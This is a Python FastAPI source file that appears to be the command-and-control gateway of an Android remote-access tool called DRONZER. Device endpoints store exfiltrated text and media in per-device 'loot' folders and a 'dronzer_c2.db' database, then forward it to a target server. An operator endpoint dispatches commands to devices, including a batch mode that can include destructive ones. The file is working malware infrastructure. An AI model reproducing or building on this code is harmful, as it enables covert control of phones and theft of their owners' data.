"""
WebSocket Gateway Routes for DRONZER Server.
Bridges live Android device sockets with persistent storage, HTTP forwarder,
and operator telemetry streams.
"""

import json
import uuid
import asyncio
import logging
from datetime import datetime, timezone
from fastapi import APIRouter, WebSocket, WebSocketDisconnect

from src.registry.registry import COMMAND_REGISTRY
from src.vault import db
from src.vault.storage import storage_manager
from src.core.forwarder import http_forwarder
from src.core.websocket_manager import ws_manager
from src.core.models import CommandOutputPayload
from src.core.config import API_SECRET_KEY
from routes.commands import dispatch_single_command_flow

logger = logging.getLogger("dronzer_websockets")
router = APIRouter()


@router.websocket("/ws/device/{device_id}")
async def websocket_device_endpoint(websocket: WebSocket, device_id: str):
    """
    WebSocket endpoint for physical DRONZER Android devices.
    When a device pushes output:
    1. Saves media/text into dynamic device folder (`server/assets/loot/{device_id}/...`).
    2. Persists text and output metadata in SQLite DB (`dronzer_c2.db`).
    3. Resolves pending execution futures.
    4. Automatically forwards HTTP request to target server.
    5. Broadcasts event to operator dashboards.
    """
    forwarded = websocket.headers.get("x-forwarded-for")
    client_ip = (
        forwarded.split(",")[0].strip()
        if forwarded
        else websocket.headers.get("x-real-ip")
        or (websocket.client.host if websocket.client else "unknown")
    )
    await ws_manager.connect_device(device_id, websocket, ip_address=client_ip)

    try:
        while True:
            raw_msg = await websocket.receive_text()
            try:
                data = json.loads(raw_msg)
            except Exception:
                data = {"type": "raw_output", "output": raw_msg}

            msg_type = data.get("type", "command_output")
            cmd_name = data.get("command", "generic").lower().removeprefix("!")
            output_content = data.get("output", raw_msg)
            out_type = data.get("output_type", "text")
            file_name = data.get("file_name")
            incoming_dispatch_id = data.get("dispatch_id")

            # Handle ping / pong keep-alive heartbeats
            is_ping = msg_type == "ping" or data.get("event") == "ping" or cmd_name == "ping"
            is_pong = msg_type == "pong" or data.get("event") == "pong" or cmd_name == "pong"

            if is_ping or is_pong:
                # 1. If device sent a ping, respond with pong
                if is_ping:
                    await websocket.send_json({"type": "pong", "timestamp": datetime.now(timezone.utc).isoformat()})

                # 2. Update device status to online and refresh last_seen
                db.set_device_status(device_id, "online")
                if device_id in ws_manager.device_metadata:
                    ws_manager.device_metadata[device_id]["status"] = "online"
                    ws_manager.device_metadata[device_id]["last_seen"] = datetime.now(timezone.utc).isoformat()

                # 3. Resolve any pending command future waiting for ping/pong
                ws_manager.resolve_pending_command(
                    device_id, "ping" if is_ping else "pong", output_content, dispatch_id=incoming_dispatch_id
                )

                # 4. Save ping asynchronously in separate file (loot/{device_id}/pings.txt), NOT in system folder
                await asyncio.to_thread(
                    storage_manager.save_ping, device_id, raw_msg if isinstance(output_content, str) else data
                )
                continue

            # Handle request for active online devices list in WebSocket mode
            if msg_type in ("get_devices", "list_devices") or (cmd_name in ("devices", "list_devices") and msg_type != "command_output"):
                online_devs = ws_manager.get_online_devices()
                blocks = []
                for d in online_devs:
                    blocks.append(f"📱 **Device:** `{d.get('model', 'Android Device')}`\n🆔 **ID:** `{d.get('device_id')}`\n🕒 **Last Seen:** `{d.get('last_seen', '')}`")
                formatted_devices = "\n\n".join(blocks)
                await websocket.send_json({
                    "type": "devices_list",
                    "formatted": formatted_devices,
                    "devices": online_devs,
                })
                continue

            # Handle peer-to-peer / device-to-device relay communication
            target_device = data.get("target_device") or data.get("target_id")
            if msg_type in ("relay", "peer_message", "p2p") or (target_device and msg_type != "command_output"):
                target_str = str(target_device).strip() if target_device else ""
                peer_payload = data.get("payload", data.get("message", output_content))
                relay_res = await ws_manager.relay_message(
                    from_device=device_id,
                    target_device=target_str,
                    payload=peer_payload,
                    message_type="peer_message",
                )
                await websocket.send_json({"type": "relay_receipt", **relay_res})
                continue

            # Handle initial hello telemetry
            if msg_type == "device_hello" or data.get("event") == "device_hello":
                dev_meta = {
                    "device_id": device_id,
                    "model": data.get("model", "Android Device"),
                    "brand": data.get("brand"),
                    "manufacturer": data.get("manufacturer"),
                    "android_version": data.get("android_version"),
                    "sdk_int": data.get("sdk_int"),
                    "battery_level": data.get("battery_level"),
                    "is_charging": data.get("is_charging"),
                }
                db.upsert_device(dev_meta, ip_address=client_ip)
                ws_manager.device_metadata[device_id] = dev_meta
                logger.info(f"Handshake    │ {device_id:<20} │ Model: {dev_meta.get('model')} | Bat: {dev_meta.get('battery_level', '?')}%")
                continue

            # Resolve pending command future (matching by dispatch_id or cmd_name)
            was_pending = ws_manager.resolve_pending_command(
                device_id, cmd_name, {"output": output_content, "file_name": file_name}, dispatch_id=incoming_dispatch_id
            )
            if was_pending:
                continue

            # Store media and write text to file asynchronously in thread pool to prevent blocking the event loop
            rel_media_path, summary_text, file_size = await asyncio.to_thread(
                storage_manager.save_payload_media,
                device_id=device_id,
                command=cmd_name,
                output_type=out_type,
                output_content=output_content,
                file_name=file_name,
            )

            # Persist in SQLite
            dispatch_id = incoming_dispatch_id or str(uuid.uuid4())
            cmd_def = COMMAND_REGISTRY.get(cmd_name)
            category = cmd_def.category.value if cmd_def else "SYSTEM_CONTROL"

            db.log_command_output(
                dispatch_id=dispatch_id,
                device_id=device_id,
                command=cmd_name,
                category=category,
                status=data.get("status", "success"),
                output_type=out_type,
                output_text=str(output_content) if out_type == "text" else summary_text,
                media_path=rel_media_path,
                file_name=file_name,
                file_size_bytes=file_size,
            )

            # Forward to target server via HTTP request
            payload = CommandOutputPayload(
                dispatch_id=dispatch_id,
                device_id=device_id,
                device_model=data.get("model", "Android Device"),
                command=cmd_name,
                category=category,
                status=data.get("status", "success"),
                output_type=out_type,
                output=output_content,
                metadata={
                    "source": "websocket_device",
                    "media_path": rel_media_path,
                    "file_size": file_size,
                },
            )
            asyncio.create_task(http_forwarder.send_output_to_server(payload))

            # Broadcast to operators
            await ws_manager.broadcast_to_operators({
                "event": "device_output",
                "device_id": device_id,
                "command": cmd_name,
                "output": summary_text,
                "media_path": rel_media_path,
                "timestamp": payload.timestamp,
            })

    except WebSocketDisconnect:
        ws_manager.disconnect_device(device_id, websocket=websocket)
    except Exception as e:
        logger.error(f"WebSocket device exception for {device_id}: {e}")
        ws_manager.disconnect_device(device_id, websocket=websocket)


@router.websocket("/ws/operator")
async def websocket_operator_endpoint(websocket: WebSocket):
    """
    WebSocket endpoint for real-time operator control and live output telemetry streaming.
    Operators can trigger commands and watch real-time HTTP forwarding receipts.
    """
    api_key = API_SECRET_KEY
    if api_key:
        token = websocket.headers.get("x-dronzer-key") or websocket.query_params.get("token")
        auth_header = websocket.headers.get("authorization", "")
        if auth_header.lower().startswith("bearer "):
            token = auth_header.split(" ", 1)[1].strip()
        if token != api_key:
            logger.warning("Auth rejected │ Unauthorized /ws/operator connection attempt")
            await websocket.close(code=4401, reason="Unauthorized: Invalid or missing DRONZER API Key.")
            return

    await ws_manager.connect_operator(websocket)
    try:
        await websocket.send_json({
            "event": "welcome",
            "message": "Connected to DRONZER FastAPI Command & WebSocket Gateway",
            "target_server_url": http_forwarder.config.target_url,
            "available_commands_count": len(COMMAND_REGISTRY),
        })

        while True:
            msg = await websocket.receive_text()
            try:
                cmd_req = json.loads(msg)
            except Exception:
                cmd_req = {"action": "execute", "command": msg.strip()}

            action = cmd_req.get("action", "execute")

            if action == "execute":
                command = cmd_req.get("command", "help")
                arg = cmd_req.get("arg")
                device_id = cmd_req.get("device_id")
                receipt = await dispatch_single_command_flow(command, arg=arg, device_id=device_id)
                await websocket.send_json({
                    "event": "execution_result",
                    "receipt": receipt.model_dump(),
                    "output": receipt.output,
                    "output_text": receipt.output_text,
                    "media_path": receipt.media_path,
                    "device_id": receipt.device_id or device_id,
                    "command": command,
                })

            elif action == "dispatch_all":
                include_destr = cmd_req.get("include_destructive", False)
                logger.info("Operator triggered batch dispatch of ALL commands over WebSocket.")
                for c_name, c_def in COMMAND_REGISTRY.items():
                    if c_def.is_destructive and not include_destr:
                        continue
                    receipt = await dispatch_single_command_flow(c_name, arg=c_def.default_arg)
                    await websocket.send_json({"event": "batch_item_sent", "receipt": receipt.model_dump()})
                    await asyncio.sleep(0.1)

            elif action == "ping":
                await websocket.send_json({"event": "pong", "timestamp": datetime.now(timezone.utc).isoformat()})

    except WebSocketDisconnect:
        ws_manager.disconnect_operator(websocket)
    except Exception as e:
        logger.error(f"WebSocket operator exception: {e}")
        ws_manager.disconnect_operator(websocket)

